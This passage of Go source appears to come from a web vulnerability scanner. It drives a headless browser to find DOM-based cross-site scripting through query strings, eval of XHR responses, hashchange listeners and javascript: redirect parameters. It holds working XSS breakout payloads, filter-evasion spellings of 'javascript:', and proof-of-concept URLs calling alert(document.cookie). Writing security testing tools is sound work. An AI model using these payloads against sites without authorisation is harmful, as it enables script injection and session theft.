			res, err := page.Timeout(3 * time.Second).Eval(fmt.Sprintf(`() => window.%s || ''`, flagName))
			if err != nil {
				continue
			}
			hit = res.Value.Str()
			if hit != "" {
				break
			}
		}
		if hit == "" {
			return nil
		}
		pocQuery := percentEncodeForQuery(humanAlertPayload(hit))
		if name != "" {
			pocQuery = name + "=" + pocQuery
		}
		if existing != "" {
			pocQuery += "&" + existing
		}
		pocURLStr := buildURL(pocQuery)
		return &Finding{
			Title:    "DOM-based Cross-Site Scripting (XSS) via URL query string (location.search)",
			Severity: SeverityHigh, Exploited: true,
			Description: fmt.Sprintf("Loading this page with a small HTML payload (variant %q) in the URL query string "+
				"caused it to actually be rendered as markup -- client-side code on this page reads location.search "+
				"(either the raw query string directly, or a specific parameter within it) and inserts it into the DOM "+
				"(document.write, innerHTML, a jQuery selector/attribute sink, or similar) without sanitizing it first. "+
				"Unlike a server-side reflection bug, this requires nothing from the server at all -- a victim just needs "+
				"to click a link with the payload already in the query string. Manual PoC (paste into your own browser -- "+
				"a real alert() popup confirms it): %s", hit, pocURLStr),
			Evidence:   fmt.Sprintf("window.%s === %q after navigating to %s", flagName, hit, testURLStr),
			URL:        pageURL,
			Screenshot: captureVisibleProof(page),
		}
	})
}

// jsEvalBreakoutVariant is one candidate delivery shape for
// TestLocationSearchJSEval -- see that function's own doc comment for
// the sink class this targets. build receives the JS snippet to embed
// as the side-effecting expression: either window.<flag>=true (real
// detection) or a real alert(document.cookie) call (the human-facing
// Manual PoC, same shape that actually fired).
type jsEvalBreakoutVariant struct {
	name  string
	build func(sideEffect string) string
}

// jsEvalBreakoutVariants covers a fundamentally different sink class
// than hashPayloadVariants: a page that reads a query value and hands
// it, unmodified, to a SAME-ORIGIN API call (XHR/fetch), then eval()s
// (or otherwise live-executes) that endpoint's own JSON-ish response
// text directly -- the value never becomes markup at all (no
// document.write/innerHTML involved), so tag-shaped payloads
// (<img onerror=...>) can never fire here no matter how they're
// delivered. PortSwigger Web Security Academy's own "Reflected DOM XSS"
// lab is the textbook case (found live, 2026-09-27): its
// searchResults.js does exactly
// `eval('var searchResultsObj = ' + xhr.responseText)`, and the
// server-side endpoint backslash-escapes a literal double-quote in the
// reflected value but never escapes a literal backslash itself -- the
// exact same "escape the escaper" bypass this project's own
// reflectedxss package already has variants for against a direct
// server-rendered reflection (see its jsBackslashDoubleQuoteBuild's own
// doc comment), just reached through a DOM/XHR sink here instead.
// Multiple shapes are tried since there's no way to know from outside
// whether the target app escapes a literal quote in the value at all,
// and whether the eval'd text is a bare quoted-JS-string statement or a
// JSON-shaped object literal whose own closing brace this payload must
// re-supply once its own trailing "//" comments out the app's original
// one. The object-literal variants wrap their side effect as
// `-(sideEffect)` rather than bare -- once the breakout closes the
// string, the parser is still mid-AssignmentExpression at that property
// VALUE position (object literal grammar), not at a fresh Statement
// boundary the way the bare-statement variants' leading ";" gives them
// -- so the closed string and the injected code need a real operator
// between them (subtraction) to keep parsing as one continuous
// expression, and the assignment itself needs parens since "-" binds
// tighter than "=" (found live, 2026-09-27: the first version of this
// omitted both, producing "Unexpected identifier"/"Invalid left-hand
// side in assignment" syntax errors that silently aborted the WHOLE
// eval before ever reaching the injected code).
func jsEvalBreakoutVariants() []jsEvalBreakoutVariant {
	return []jsEvalBreakoutVariant{
		{"eval-context bare statement, double-quote breakout", func(s string) string { return `";` + s + `;//` }},
		{"eval-context bare statement, single-quote breakout", func(s string) string { return `';` + s + `;//` }},
		{"eval-context bare statement, backslash-prepended double-quote bypass", func(s string) string { return `\";` + s + `;//` }},
		{"eval-context bare statement, backslash-prepended single-quote bypass", func(s string) string { return `\';` + s + `;//` }},
		{"eval-context JSON object-literal closing, double-quote breakout", func(s string) string { return `"-(` + s + `)}//` }},
		{"eval-context JSON object-literal closing, backslash-prepended double-quote bypass", func(s string) string { return `\"-(` + s + `)}//` }},
	}
}

// TestLocationSearchJSEval is TestLocationSearch's own sibling for the
// eval()-of-an-XHR-response sink class jsEvalBreakoutVariants targets --
// see that function's own doc comment. Reuses discoverSearchParamKeys'
// instrumentation-based key discovery and the same bare/named delivery
// slots TestLocationSearch already established (no hardcoded assumption
// about which parameter name or endpoint path this app happens to use),
// but each payload SHAPE here must be delivered and checked on its own
// (unlike hashPayloadVariants' tag-based shapes, these are mutually
// exclusive JS-syntax completions of the SAME statement -- concatenating
// them the way hashPayloadVariants' own combinedHTML does would corrupt
// every one of them at once).
func TestLocationSearchJSEval(page *rod.Page, pageURL string, open ...TabOpener) *Finding {
	base, err := url.Parse(pageURL)
	if err != nil {
		return nil
	}
	defer restorePage(page, pageURL)

	candidateSlots := append([]string{""}, discoverSearchParamKeys(page, pageURL)...)
	candidateSlots = append(candidateSlots, "search", "q", "query", "term", "s")
	seenSlot := map[string]bool{}
	var slots []string
	for _, s := range candidateSlots {
		if seenSlot[s] {
			continue
		}
		seenSlot[s] = true
		slots = append(slots, s)
	}

	buildURL, existing := queryTarget(base)
	variants := jsEvalBreakoutVariants()

	// Every (slot, variant) pair is its own independent full navigation --
	// run spread across helper tabs in the same slot-major order the
	// nested loop used (see runAttempts).
	return runAttempts(page, firstOpener(open), len(slots)*len(variants), func(page *rod.Page, i int) *Finding {
		name, variant := slots[i/len(variants)], variants[i%len(variants)]
		{
			flagName := randomFlagName("__bbtoolDomXssSearchEvalHit_")
			encodedPayload := percentEncodeForQuery(variant.build("window." + flagName + "=true"))
			var rawQuery strings.Builder
			if name == "" {
				rawQuery.WriteString(encodedPayload)
			} else {
				rawQuery.WriteString(name)
				rawQuery.WriteByte('=')
				rawQuery.WriteString(encodedPayload)
			}
			if existing != "" {
				rawQuery.WriteByte('&')
				rawQuery.WriteString(existing)
			}
			testURLStr := buildURL(rawQuery.String())

			if err := page.Timeout(5 * time.Second).Navigate(testURLStr); err != nil {
				return nil
			}
			// The eval() call this targets is the callback of an
			// asynchronous same-origin XHR/fetch the page's own script
			// issues on load, not a synchronous effect of navigation
			// itself -- WaitStable's DOM-mutation-based signal already
			// covers the common case (a real app updates its own DOM
			// once that response arrives), but a short fixed grace
			// window on top guards against a round-trip that completes
			// with no further DOM mutation for WaitStable to observe.
			_ = page.Timeout(3 * time.Second).WaitStable(400 * time.Millisecond)
			time.Sleep(300 * time.Millisecond)

			res, err := page.Timeout(3 * time.Second).Eval(fmt.Sprintf(`() => window.%s === true`, flagName))
			if err != nil || !res.Value.Bool() {
				return nil
			}

			pocPayload := variant.build("alert(document.cookie)")
			pocQuery := percentEncodeForQuery(pocPayload)
			if name != "" {
				pocQuery = name + "=" + pocQuery
			}
			if existing != "" {
				pocQuery += "&" + existing
			}
			pocURLStr := buildURL(pocQuery)
			return &Finding{
				Title:    "Reflected DOM-based Cross-Site Scripting (XSS) via eval() of an XHR/fetch response",
				Severity: SeverityHigh, Exploited: true,
				Description: fmt.Sprintf("Loading this page with a JS-string-breakout payload (variant %q) in the URL "+
					"query string caused it to actually EXECUTE as JavaScript (confirmed via real DOM/window state) -- "+
					"client-side code on this page forwards a query value to a same-origin API call (XHR/fetch) and "+
					"then eval()s (or otherwise live-executes) that response's own JSON-ish text directly, with the "+
					"server-side endpoint escaping a literal quote character but not a literal backslash, letting this "+
					"payload's own leading backslash neutralize that escaping and break out of the string. This is a "+
					"pure client-side/DOM-based vulnerability distinct from a markup-insertion sink (document.write/"+
					"innerHTML): no HTML tag is ever created at all, so a WAF or filter looking only for \"<script>\"/"+
					"event-handler-shaped payloads would miss this entirely. Manual PoC (paste into your own browser -- "+
					"a real alert() popup confirms it): %s",
					variant.name, pocURLStr),
				Evidence:   fmt.Sprintf("window.%s === true after navigating to %s", flagName, testURLStr),
				URL:        pageURL,
				Screenshot: captureVisibleProof(page),
			}
		}
	})
}

// TestHashChangeEvent covers DOM XSS via a "hashchange" event listener
// (PortSwigger Web Security Academy lab: "DOM XSS in jQuery selector
// sink using a hashchange event") -- the complementary case to
// TestLocationHash: some pages read location.hash once on initial load
// (what TestLocationHash's own fresh-navigation approach targets), but
// a real, common pattern (jQuery's own $(location.hash) as a selector
// is the textbook example: it both SELECTS and, for a hash shaped like
// a raw HTML string rather than a real "#id", CREATES a new DOM element
// from it) instead listens for the hashchange EVENT and re-reads the
// new hash value at THAT point. TestLocationHash's own forced fresh
// navigation specifically does NOT trigger this: a same-document hash
// change is required to fire a real hashchange event at all, which is
// exactly what this test does instead -- setting location.hash via JS,
// with no page reload, so any real listener actually receives it.
func TestHashChangeEvent(page *rod.Page, pageURL string) *Finding {
	flagName := randomFlagName("__bbtoolDomXssHashChangeHit_")
	variants := hashPayloadVariants(flagName)
	var combinedHTML string
	for _, v := range variants {
		combinedHTML += v.html
	}

	script := fmt.Sprintf(`() => { window.__bbtoolOrigHash = location.hash; location.hash = %q; }`, combinedHTML)
	if _, err := page.Timeout(5 * time.Second).Eval(script); err != nil {
		return nil
	}
	_ = page.Timeout(3 * time.Second).WaitStable(400 * time.Millisecond)

	// Best-effort restore of the original hash -- unlike
	// TestLocationHash/TestLocationSearch, this never navigates away at
	// all (a same-document hash change only), so there's no full-page
	// restorePage to do; but if the page turned out genuinely
	// vulnerable, the injected markup is now really sitting in the live
	// DOM (that's the whole proof), which could otherwise confuse the
	// crawl's own subsequent link/script extraction on this same tab --
	// restoring the hash alone doesn't undo an already-inserted element,
	// but does stop any hashchange-triggered re-render loop from firing
	// again on whatever happens next.
	_, _ = page.Timeout(2 * time.Second).Eval(`() => { if (window.__bbtoolOrigHash !== undefined) location.hash = window.__bbtoolOrigHash; }`)

	res, err := page.Timeout(3 * time.Second).Eval(fmt.Sprintf(`() => window.%s || ''`, flagName))
	if err != nil {
		return nil
	}
	hit := res.Value.Str()
	if hit == "" {
		return nil
	}
	return &Finding{
		Title:    "DOM-based Cross-Site Scripting (XSS) via hashchange event listener",
		Severity: SeverityHigh, Exploited: true,
		Description: fmt.Sprintf("Changing the URL fragment via JavaScript (no page reload -- a real hashchange event, "+
			"the same way a user clicking an in-page anchor link triggers one) with a small HTML payload (variant %q) "+
			"caused it to actually be rendered as markup -- this page has a \"hashchange\" event listener that reads "+
			"the new location.hash value and inserts it into the DOM (a jQuery $(location.hash) selector/creation "+
			"call is the textbook example) without sanitizing it first. A victim just needs to click a link with the "+
			"payload in the fragment, or an in-page link that changes the hash while already on this page. Manual PoC "+
			"(paste into your own browser -- a real alert() popup confirms it): %s#%s", hit, pageURL, humanAlertPayload(hit)),
		Evidence:   fmt.Sprintf("window.%s === %q after setting location.hash on %s", flagName, hit, pageURL),
		URL:        pageURL,
		Screenshot: captureVisibleProof(page),
	}
}

// redirectSchemeVariants are the javascript: URI SPELLINGS tried
// against every candidate redirect param name -- see each entry's own
// comment. PortSwigger Web Security Academy's own "Reflected XSS in a
// JavaScript URL with some characters blocked" lab has no single
// portable solution (the real lab's own answer is specific to that
// exact application's own object-literal-shaped parsing bug) -- what
// DOES generalize, and is what this table actually implements, is the
// well-documented class of technique it teaches: a naive scheme filter
// that blocks the literal substring "javascript:" (case-sensitively or
// not) while a real browser tolerates variations that filter was never
// written to recognize.
var redirectSchemeVariants = []struct {
	name   string
	scheme string
}{
	{"javascript:", "javascript:"},
	// Browsers strip TAB/newline/carriage-return characters out of a
	// URL before parsing its scheme, so "java<TAB>script:" is read as a
	// real javascript: URI by the browser while never containing the
	// literal blocked substring at all -- a documented technique (OWASP
	// XSS Filter Evasion Cheat Sheet, PortSwigger's own XSS cheat
	// sheet).
	{"java<TAB>script: (embedded control character)", "java\tscript:"},
	{"java<LF>script: (embedded control character)", "java\nscript:"},
	// A filter doing a case-SENSITIVE substring match for "javascript:"
	// never recognizes this as the same scheme, but URI scheme names
	// are case-insensitive per RFC 3986 and every real browser parses
	// this identically to the lowercase form.
	{"JaVaScRiPt: (case variation)", "JaVaScRiPt:"},
}

// TestRedirectParamScheme covers DOM XSS via a javascript: URI accepted
// as the value of a redirect-shaped query parameter: client-side
// redirect logic (window.location.href = getParam('dest'), or building
// a real <a href> from a redirect/next/return_to-style parameter)
// that doesn't validate the parameter's URI SCHEME, so a javascript:
// value executes -- either immediately (if the page assigns it to
// location.href right away) or on click (if it becomes a real anchor's
// href). Reuses openredirect.CandidateParamNames rather than
// maintaining a second copy of the same well-known parameter-name list.
// A page whose redirect parameter (if it has one at all) is never
// actually used for a real client-side redirect will correctly produce
// no finding here -- this can false-negative, which is expected and
// fine; it must never guess.
func TestRedirectParamScheme(page *rod.Page, pageURL string, open ...TabOpener) *Finding {
	base, err := url.Parse(pageURL)
	if err != nil {
		return nil
	}
	// Every (variant, batch) pair is its own independent navigation, run
	// spread across helper tabs in the same variant-major, batch-order the
	// nested loops used (see runAttempts). The page is restored once at
	// the end instead of after every batch: each batch is a fresh full
	// navigation anyway, so the in-between reload only cost time.
	defer restorePage(page, pageURL)
	type job struct {
		name, scheme string
		batch        []string
	}
	var jobs []job
	names := openredirect.CandidateParamNames
	for _, variant := range redirectSchemeVariants {
		for start := 0; start < len(names); start += redirectParamBatchSize {
			end := start + redirectParamBatchSize
			if end > len(names) {
				end = len(names)
			}
			jobs = append(jobs, job{variant.name, variant.scheme, names[start:end]})
		}
	}
	return runAttempts(page, firstOpener(open), len(jobs), func(tab *rod.Page, i int) *Finding {
		j := jobs[i]
		return testRedirectParamBatch(tab, base, pageURL, j.name, j.scheme, j.batch)
	})
}

// redirectParamBatchSize caps how many candidate param names get
// combined into ONE test URL. Found live (2026-09-26, the exact
// PortSwigger "DOM XSS in jQuery anchor href attribute sink" lab): with
// all ~30+ candidate names combined into a single URL (the original,
// unbatched version of this function), the combined query string ran
// past 2100 characters and the lab's own server rejected it outright
// with HTTP 400 {"error":"Request path too long"} BEFORE the page's
// vulnerable script ever rendered -- this check had been silently
// failing this exact way against this exact lab all along, independent
// of the separate missing-"returnPath" gap fixed alongside this one.
// This is the identical bug SHAPE already found and fixed in
// TestLocationSearch (see that function's own history) but this
// function never received the same fix. 6 names per batch keeps the
// combined URL under ~500 characters (well under any real server's
// limit, verified against this exact lab's own tight ~2100-character
// threshold), while still testing 6 names per navigation instead of
// regressing all the way back to one navigation per name.
const redirectParamBatchSize = 6

// testRedirectParamBatch tests one URI-scheme spelling (see
// redirectSchemeVariants) against exactly one batch of
// openredirect.CandidateParamNames (see redirectParamBatchSize for why
// batches rather than all names in one URL). It does NOT restore page
// afterwards: TestRedirectParamScheme restores the shared crawl tab once,
// after every batch has run (the restore exists for the crawl's own
// link extraction after domxss returns -- found live 2026-09-21,
// computerchaupati.in, a WAF 403 page left on the tab stopped the crawl
// at 1 page), and each batch is a fresh full navigation of its own, so a
// restore between batches only added one extra page load per batch.
func testRedirectParamBatch(page *rod.Page, base *url.URL, pageURL, variantName, scheme string, batchNames []string) *Finding {
	// Every name in ONE batch is set SIMULTANEOUSLY in one URL, each
	// with its own uniquely-flagged javascript: payload, and tested
	// with a single real navigation instead of one navigation per name.
	// Safe to combine: a javascript: URI sitting unused in a query
	// param that the page's own code never reads does nothing on its
	// own -- only the specific param name the page's vulnerable
	// redirect logic actually looks at gets assigned to
	// window.location.href (or built into a real <a href>) and
	// executes, so having a handful of harmless extra params alongside
	// it changes nothing about whether the real one fires.
	flagNames := make(map[string]string, len(batchNames)) // param name -> flag name
	q := base.Query()
	for _, name := range batchNames {
		flagName := randomFlagName("__bbtoolDomXssRedirHit_")
		flagNames[name] = flagName
		q.Set(name, scheme+"window."+flagName+"=true")
	}
	testURL := *base
	testURL.RawQuery = q.Encode()

	if err := page.Timeout(5 * time.Second).Navigate(testURL.String()); err != nil {
		return nil
	}
	_ = page.Timeout(3 * time.Second).WaitStable(400 * time.Millisecond)

	if f := checkRedirectFlags(page, base, pageURL, variantName, scheme, flagNames); f != nil {
		return f
	}

	// A javascript: URI sitting in an <a href="..."> (rather than being
	// assigned straight to window.location.href) never auto-executes on
	// page load -- it only fires on a real navigation/click, exactly
	// PortSwigger's own "DOM XSS in jQuery anchor href attribute sink
	// using location.search source" lab shape (its "back" link is built
	// via jQuery's $(...).attr('href', returnPath)). Found live
	// (2026-09-26): the check above alone ran against that exact lab and
	// never fired, because nothing here ever clicked the resulting
	// anchor. xssverify.ClickInjectedProbesIfPresent already solves this
	// exact click-required-sink problem for reflectedxss/storedxss (a
	// real CDP mouse click, not a plain JS .click() -- see its own doc
	// comment for why that distinction matters), reused here instead of
	// duplicating it: each flag name is our OWN synthetic marker text
	// already embedded in the href we set above, so it's safe to click
	// unconditionally, same reasoning as every existing caller. All flag
	// names in this batch are passed in ONE call (not one call per name
	// -- see ClickInjectedProbesIfPresent's own doc comment for why
	// looping this was wasteful) since they're all live on the page
	// simultaneously already; one combined DOM scan/click/settle pass
	// finds and clicks every one of them exactly as a per-name loop did.
	flagList := make([]string, 0, len(flagNames))
	for _, flagName := range flagNames {
		flagList = append(flagList, flagName)
	}
	xssverify.ClickInjectedProbesIfPresent(page, flagList)
	return checkRedirectFlags(page, base, pageURL, variantName, scheme, flagNames)
}

// checkRedirectFlags is testRedirectParamBatch's own shared
// flag-checking body -- called once right after navigation (catches an
// auto-executing sink) and, if that finds nothing, once more after
// ClickInjectedProbeIfPresent has tried clicking every candidate
// element (catches a click-required attribute sink).
//
// The actual navigation that ran this check combined up to 6 unrelated
// params into one URL (see testRedirectParamBatch's own doc comment for
// why), but that combined URL is deliberately never shown in a finding:
// user feedback (2026-09-26) was that the evidence URL looked
// needlessly huge and made it unclear which of the 6 params actually
// did anything when read by hand. Only the ONE param that really
// triggered (name/flagName) is real; the other 5 in that batch are
// inert filler the page's own JS never reads (see
// testRedirectParamBatch's own doc comment) and add nothing but noise
// to a human reading the finding. Both Evidence and the Description's
// manual PoC instead reconstruct a MINIMAL single-param URL, so a human
// copy-pasting either one gets exactly the one param that matters.
func checkRedirectFlags(page *rod.Page, base *url.URL, pageURL, variantName, scheme string, flagNames map[string]string) *Finding {
	for name, flagName := range flagNames {
		res, err := page.Timeout(3 * time.Second).Eval(fmt.Sprintf(`() => window.%s === true`, flagName))
		if err != nil || !res.Value.Bool() {
			continue
		}
		pocQ := base.Query()
		pocQ.Set(name, scheme+"alert(document.domain)")
		pocURL := *base
		pocURL.RawQuery = pocQ.Encode()
		minQ := base.Query()
		minQ.Set(name, scheme+"window."+flagName+"=true")
		minURL := *base
		minURL.RawQuery = minQ.Encode()
		return &Finding{
			Title:    "DOM-based Cross-Site Scripting (XSS) via javascript: URI in redirect parameter " + name,
			Severity: SeverityHigh, Exploited: true,
			Description: fmt.Sprintf("Setting the %q parameter to a javascript: URI (variant: %s) caused it to actually "+
				"execute in the browser -- client-side redirect logic on this page (window.location.href assignment, "+
				"or building a real <a href> from this parameter) doesn't validate the URI scheme before using the "+
				"value, so a javascript: value runs arbitrary script instead of navigating anywhere. A victim just "+
				"needs to click a link with this parameter already set. Manual PoC (paste into your own browser -- "+
				"a real alert() popup confirms it): %s", name, variantName, pocURL.String()),
			Evidence:   fmt.Sprintf("window.%s === true after navigating to %s", flagName, minURL.String()),
			URL:        pageURL,
			Screenshot: captureVisibleProof(page),
		}
	}
	return nil
}
